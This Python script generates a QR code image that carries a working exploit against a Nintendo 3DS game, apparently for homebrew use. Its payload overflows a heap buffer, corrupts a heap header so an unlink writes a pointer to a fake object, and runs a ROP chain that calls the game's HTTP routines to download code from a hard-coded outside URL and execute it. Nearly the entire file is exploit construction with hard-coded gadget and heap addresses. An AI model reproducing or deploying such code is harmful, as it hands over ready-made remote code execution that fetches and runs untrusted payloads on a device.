#!/usr/bin/env python3
import os
import struct

import qrcode
import qrcode.base
import qrcode.util
from PIL import Image, ImageDraw
from qrcode.constants import ERROR_CORRECT_L
from qrcode.util import BitBuffer, create_bytes

NEW3DS = 1

# QR result buffer and adjacent heap blocks.
B = 0x326961A4
# The copy starts at B+0x25; three padding bytes place the object at aligned B+0x28.
P = B + 0x28
N = B + 0x997B4
H0 = B - 0x1C0628
# NEXT_BLOCK_ADDR = N + 0x480
NEXT_BLOCK_ADDR = N + 0x1080

N_CAP = 0x00000458
N_FLAGS = 0x04070000

if NEW3DS == 1:
    # Game objects
    FIELD_ENTRY_ADDR = 0xca42a9c
    HTTP_URL = b"http://tekito.cloudfree.jp/hax/i?nj\x00"
else:
    FIELD_ENTRY_ADDR = 0x08E42A9C
    HTTP_URL = b"http://tekito.cloudfree.jp/hax/i?oj\x00"
    
TARGET_REF_ADDR = FIELD_ENTRY_ADDR + 0x14

# Functions and ROP gadgets for this game version.
PIVOT = 0x0011E5A8  # Context load and stack pivot
POP_R0_TO_R3_R10_PC = 0x0019F1C0  # POP {R0-R3,R10,PC}
POP_LR_PC = 0x0011E5C0  # POP {LR,PC}
POP_R1_PC = 0x003005EC  # POP {R1,PC}
POP_R0_PC = 0x00112234  # POP {R0,PC}
# LDM R2, {R0,R1,R3,R4,R5,R6,R7,R8,IP,SP,LR,PC}
LDM_R2_SP_PC = 0x0010320C
LDR_R0_R1 = 0x005A0B18  # LDR R0,[R1]; BX LR
STR_R0_R1 = 0x0010AF40  # STR R0,[R1]; BX LR
RET_LR = 0x0056FE20  # BX LR

# HTTP manager and functions used by the ROP version of HttpGet().
G_HTTP_SLOT = 0x0068F180  # *(void**)g_http
HTTP_OPEN = 0x0026FEB8  # Open(g_http, url, 1)
HTTP_BEGIN = 0x0026FE28  # Begin(g_http, handle)
HTTP_RECV = 0x0026FDB0  # Recv(g_http, handle, buf, size)
HTTP_BUF = 0x30000000
HTTP_SIZE = 0x1000

# Payload object layout.
PREFIX_LEN = 0x03
OBJ_LEN = 0x218
FIRST_SEGMENT_LEN = PREFIX_LEN + OBJ_LEN

INITIAL_STACK_OFF = 0x078
# PIVOT contexts: +0x00..+0x0C = R0..R3, +0x34 = stack top,
# +0x38 = LR after the call, +0x3C = function to call,
# +0x40.. = continuation stack.
# CTX_BEGIN stays at P+0x178: the game reads state fields around
# P+0x174..P+0x187 before the pivot, so the context must not move into
# that area.
CTX_OPEN = P + 0x0D0
CTX_BEGIN = P + 0x178
CTX_RECV = P + 0x1C0

# The URL lives in the otherwise unused r4-r12 fields of the Begin context.
# Begin is a leaf function, so those registers are not read.
URL_OFF = CTX_BEGIN - P + 0x10

# QR image configuration.
QR_VERSION = 17
QR_ECC = ERROR_CORRECT_L
QR_MASK = 1

# from https://github.com/topics/3ds-homebrew
LOGO_FILENAME = "3ds-homebrew.png"
LOGO_MODULES = 11
LOGO_BADGE_MODULES = 14


def p32(buf, off, val):
    struct.pack_into("<I", buf, off, val)


def build_fake_object():
    b = bytearray(OBJ_LEN)
    object_addr = P

    # First-stage object. sub_12AB70 reads [P], then [P+0x40], and calls PIVOT.
    # P+0x20..P+0x74 doubles as the fake vtable (base = P+0x20).
    # Slots not used by the chain must return safely (RET_LR = BX LR).
    p32(b, 0x00, object_addr + 0x20)
    p32(b, 0x14, 1)  # object data field, not used by the chain
    for off in range(0x20, 0x78, 4):
        p32(b, off, RET_LR)
    p32(b, 0x34, object_addr + INITIAL_STACK_OFF)  # PIVOT: LR = new SP
    p32(b, 0x3C, POP_R0_TO_R3_R10_PC)  # PIVOT: PC after stack move
    p32(b, 0x40, PIVOT)  # [P]+0x20 -> [P+0x40]

    def pop_r0_to_r3_r10_pc(off, r0, r1, r2, r3, r10, pc):
        p32(b, off + 0x00, r0)
        p32(b, off + 0x04, r1)
        p32(b, off + 0x08, r2)
        p32(b, off + 0x0C, r3)
        p32(b, off + 0x10, r10)
        p32(b, off + 0x14, pc)

    def pop_lr_pc(off, lr, pc):
        p32(b, off + 0x00, lr)
        p32(b, off + 0x04, pc)

    def pop_r1_pc(off, r1, pc):
        p32(b, off + 0x00, r1)
        p32(b, off + 0x04, pc)

    def pop_r0_pc(off, r0, pc):
        p32(b, off + 0x00, r0)
        p32(b, off + 0x04, pc)

    # Initial ROP chain: load *(void**)G_HTTP_SLOT and store it in every
    # context, then enter the Open context through PIVOT.
    off = INITIAL_STACK_OFF
    pop_r0_to_r3_r10_pc(off, 0, G_HTTP_SLOT, 0, 0, 0, POP_LR_PC)
    off += 0x18
    pop_lr_pc(off, POP_R1_PC, LDR_R0_R1)
    off += 0x08

    for dest in (CTX_OPEN, CTX_BEGIN):
        pop_r1_pc(off, dest, POP_LR_PC)
        off += 0x08
        pop_lr_pc(off, POP_R1_PC, STR_R0_R1)
        off += 0x08
    pop_r1_pc(off, CTX_RECV, POP_LR_PC)
    off += 0x08
    pop_lr_pc(off, POP_R0_PC, STR_R0_R1)
    off += 0x08
    pop_r0_pc(off, CTX_OPEN, PIVOT)
    off += 0x08
    assert off == CTX_OPEN - object_addr

    def build_context(ctx, r0, r1, r2, r3, lr, pc):
        base = ctx - object_addr
        p32(b, base + 0x00, r0)
        p32(b, base + 0x04, r1)
        p32(b, base + 0x08, r2)
        p32(b, base + 0x0C, r3)
        for o in range(0x10, 0x34, 4):
            p32(b, base + o, 0)
        p32(b, base + 0x34, ctx + 0x40)
        p32(b, base + 0x38, lr)
        p32(b, base + 0x3C, pc)

    # Open context. r0 is filled at runtime from G_HTTP_SLOT.
    build_context(CTX_OPEN, 0, object_addr + URL_OFF, 1, 0,
                  POP_R1_PC, HTTP_OPEN)

    # Open returns the handle in r0, but the real function clobbers LR
    # internally. Set LR explicitly before every store instead of assuming
    # LR still points at POP_R1_PC.
    off = CTX_OPEN - object_addr + 0x40
    pop_r1_pc(off, CTX_BEGIN + 0x04, POP_LR_PC)
    off += 0x08
    pop_lr_pc(off, POP_R1_PC, STR_R0_R1)
    off += 0x08
    pop_r1_pc(off, CTX_RECV + 0x04, POP_LR_PC)
    off += 0x08
    pop_lr_pc(off, POP_R0_PC, STR_R0_R1)
    off += 0x08
    pop_r0_pc(off, CTX_BEGIN, PIVOT)
    off += 0x08
    assert off == CTX_OPEN - object_addr + 0x68

    build_context(CTX_BEGIN, 0, 0, 0, 0, POP_R0_PC, HTTP_BEGIN)
    pop_r0_pc(CTX_BEGIN - object_addr + 0x40, CTX_RECV, PIVOT)
    assert CTX_BEGIN - object_addr + 0x48 == CTX_RECV - object_addr

    # Recv is the last HTTP call. After it returns, load R2=HTTP_BUF and
    # execute LDM R2,{...,SP,LR,PC}. The downloaded co.bin controls the new
    # SP/PC and the rest of the ROP chain.
    build_context(CTX_RECV, 0, 0, HTTP_BUF, HTTP_SIZE,
                  POP_R0_TO_R3_R10_PC, HTTP_RECV)
    pop_r0_to_r3_r10_pc(CTX_RECV - object_addr + 0x40,
                        0, 0, HTTP_BUF, 0, 0, LDM_R2_SP_PC)
    assert CTX_RECV - object_addr + 0x58 == OBJ_LEN

    # The URL occupies the Begin context's unused r4-r12 fields.
    b[URL_OFF:URL_OFF + len(HTTP_URL)] = HTTP_URL
    return b


def build_fake_heap_header():
    b = bytearray(40)
    # ctrl=0: the H0 free path sees [N]!=Dev and returns, leaving N in the
    # physical list without coalescing it.
    # +0x10 (owner) is used only as the link base N+0x20/N+0x24; its value
    # is never read. +0x14 is cleared by sub_13F9E4 before any read.
    p32(b, 0x00, 0)
    p32(b, 0x04, H0)  # prev physical block
    p32(b, 0x08, NEXT_BLOCK_ADDR)  # next physical block
    p32(b, 0x18, N_CAP)  # size used when H0+N are coalesced
    p32(b, 0x1C, N_FLAGS)  # bit24 clear = free block
    p32(b, 0x20, P)  # fake fd -> unlink writes [TARGET_REF_ADDR]=P
    p32(b, 0x24, TARGET_REF_ADDR - 0x20)  # fake bk
    return b


def build_first_segment():
    b = bytearray(FIRST_SEGMENT_LEN)
    b[0:PREFIX_LEN] = b'\xEC' * PREFIX_LEN
    blk = build_fake_object()
    b[PREFIX_LEN:PREFIX_LEN + len(blk)] = blk
    return b


def build_declared_lengths(total):
    remaining = total
    out = []
    while remaining > 65535:
        out.append(65535)
        remaining -= 65535
    out.append(remaining)
    return out


DECLARED_LENGTHS = build_declared_lengths(N - (B + 0x25) - FIRST_SEGMENT_LEN)


def build_bitstream():
    bits = []

    def put(val, n):
        for i in range(n - 1, -1, -1):
            bits.append((val >> i) & 1)

    put(0b0100, 4)
    put(FIRST_SEGMENT_LEN, 16)
    for by in build_first_segment():
        put(by, 8)
    for count in DECLARED_LENGTHS:
        put(0b0011, 4)
        put(0, 4)
        put(0, 4)
        put(0, 8)
        put(0b0100, 4)
        put(count, 16)
    put(0b0100, 4)
    put(40, 16)
    for by in build_fake_heap_header():
        put(by, 8)
    put(0b0000, 4)
    while len(bits) % 8:
        bits.append(0)
    out = bytearray()
    for i in range(0, len(bits), 8):
        v = 0
        for j in range(8):
            v = (v << 1) | bits[i + j]
        out.append(v)
    return out


def add_center_logo(img, here, scale):
    logo_path = os.path.join(here, LOGO_FILENAME)
    if not os.path.isfile(logo_path):
        raise FileNotFoundError(
            f"Logo image not found: {logo_path}. "
            f"Place {LOGO_FILENAME} beside this script."
        )

    logo_size = LOGO_MODULES * scale
    badge_size = LOGO_BADGE_MODULES * scale
    logo = Image.open(logo_path).convert("RGBA")
    logo = logo.resize((logo_size, logo_size), Image.Resampling.LANCZOS)
    circle_mask = Image.new("L", (logo_size, logo_size), 0)
    ImageDraw.Draw(circle_mask).ellipse(
        (0, 0, logo_size - 1, logo_size - 1), fill=255
    )
    logo.putalpha(circle_mask)

    badge = Image.new("RGBA", (badge_size, badge_size), (0, 0, 0, 0))
    ImageDraw.Draw(badge).ellipse(
        (0, 0, badge_size - 1, badge_size - 1),
        fill=(255, 255, 255, 255),
        outline=(220, 226, 232, 255),
        width=max(1, scale // 4),
    )
    badge.alpha_composite(
        logo,
        ((badge_size - logo_size) // 2, (badge_size - logo_size) // 2),
    )

    result = img.convert("RGBA")
    result.alpha_composite(
        badge,
        ((result.width - badge_size) // 2, (result.height - badge_size) // 2),
    )
    return result.convert("RGB")


def build_image():
    scale = 8
    border = 4
    rs = qrcode.base.rs_blocks(QR_VERSION, QR_ECC)
    cap = sum(block.data_count for block in rs)
    data = build_bitstream()
    i = 0
    while len(data) < cap:
        data.append(0xEC if i % 2 == 0 else 0x11)
        i += 1

    def custom_create_data(version, error_correction, data_list):
        # Keep the callback signature; encode the prepared data instead of data_list.
        buf = BitBuffer()
        for by in data:
            buf.put(by, 8)
        return create_bytes(buf, qrcode.base.rs_blocks(version, error_correction))

    qrcode.util.create_data = custom_create_data
    qr = qrcode.QRCode(version=QR_VERSION, error_correction=QR_ECC, box_size=1,
                       border=0, mask_pattern=QR_MASK)
    qr.make(fit=False)
    modules = qr.modules

    dim = (len(modules) + 2 * border) * scale
    W, H = 800, 800
    img = Image.new("L", (W, H), 255)
    ox = (W - dim) // 2
    oy = (H - dim) // 2
    for y, row in enumerate(modules):
        for x, dark in enumerate(row):
            if dark:
                x0 = ox + (x + border) * scale
                y0 = oy + (y + border) * scale
                for dy in range(scale):
                    for dx in range(scale):
                        img.putpixel((x0 + dx, y0 + dy), 0)
    here = os.path.dirname(os.path.abspath(__file__))
    img = add_center_logo(img, here, scale)
    img.save(os.path.join(here, "qr.png"))


if __name__ == "__main__":
    build_image()
